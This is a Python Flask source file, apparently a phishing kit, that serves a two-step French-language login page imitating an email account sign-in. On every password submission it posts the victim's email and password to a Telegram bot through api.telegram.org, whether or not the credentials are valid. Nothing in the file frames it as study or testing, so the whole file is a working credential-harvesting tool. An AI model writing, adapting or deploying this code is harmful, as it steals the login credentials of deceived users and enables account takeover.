from flask import Flask, render_template, request, session, redirect, url_for
import os
import requests
from dotenv import load_dotenv

load_dotenv()

app = Flask(__name__)
app.secret_key = os.getenv("FLASK_SECRET_KEY")

BOT_TOKEN = os.getenv("TELEGRAM_TOKEN")
CHAT_ID = os.getenv("TELEGRAM_CHAT_ID")

USERS = {
    "admin@test.com": "1234"
}

def send_telegram(email, password):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    message = f"🔐 Nouvelle connexion\n📧 Email: {email}\n🔑 Password: {password}"
    data = {"chat_id": CHAT_ID, "text": message}
    try:
        requests.post(url, data=data, timeout=5)
    except Exception as e:
        print("Telegram error:", e)

# --- ROUTES ---

@app.route("/", methods=["GET"])
def home():
    return render_template("login.html")


@app.route("/login", methods=["POST"])
def login():
    email = request.form.get("email")
    if not email:
        return redirect(url_for("home"))
    session["pending_email"] = email
    return redirect(url_for("password"))


@app.route("/password", methods=["GET", "POST"])
def password():
    email = session.get("pending_email")
    if not email:
        return redirect(url_for("home"))

    error = None

    if request.method == "POST":
        pwd = request.form.get("password", "")
        keep_signed = request.form.get("keep_signed_in") == "on"

        # Envoi sur Telegram
        send_telegram(email, pwd)

        if not pwd:
            error = "Veuillez entrer le mot de passe."
        elif USERS.get(email) == pwd:
            session["user"] = email
            session.permanent = keep_signed
            session.pop("pending_email", None)
            return redirect(url_for("welcome"))
        else:
            error = "Votre compte ou mot de passe est incorrect."

    return render_template("password.html", email=email, error=error)


@app.route("/welcome")
def welcome():
    user = session.get("user")
    if not user:
        return redirect(url_for("home"))
    return render_template("welcome.html", user=user)


@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("home"))


@app.route("/back")
def back_to_email():
    session.pop("pending_email", None)
    return redirect(url_for("home"))


# --- RUN SERVER ---
if __name__ == "__main__":
    app.run(debug=True, host="0.0.0.0", port=5000)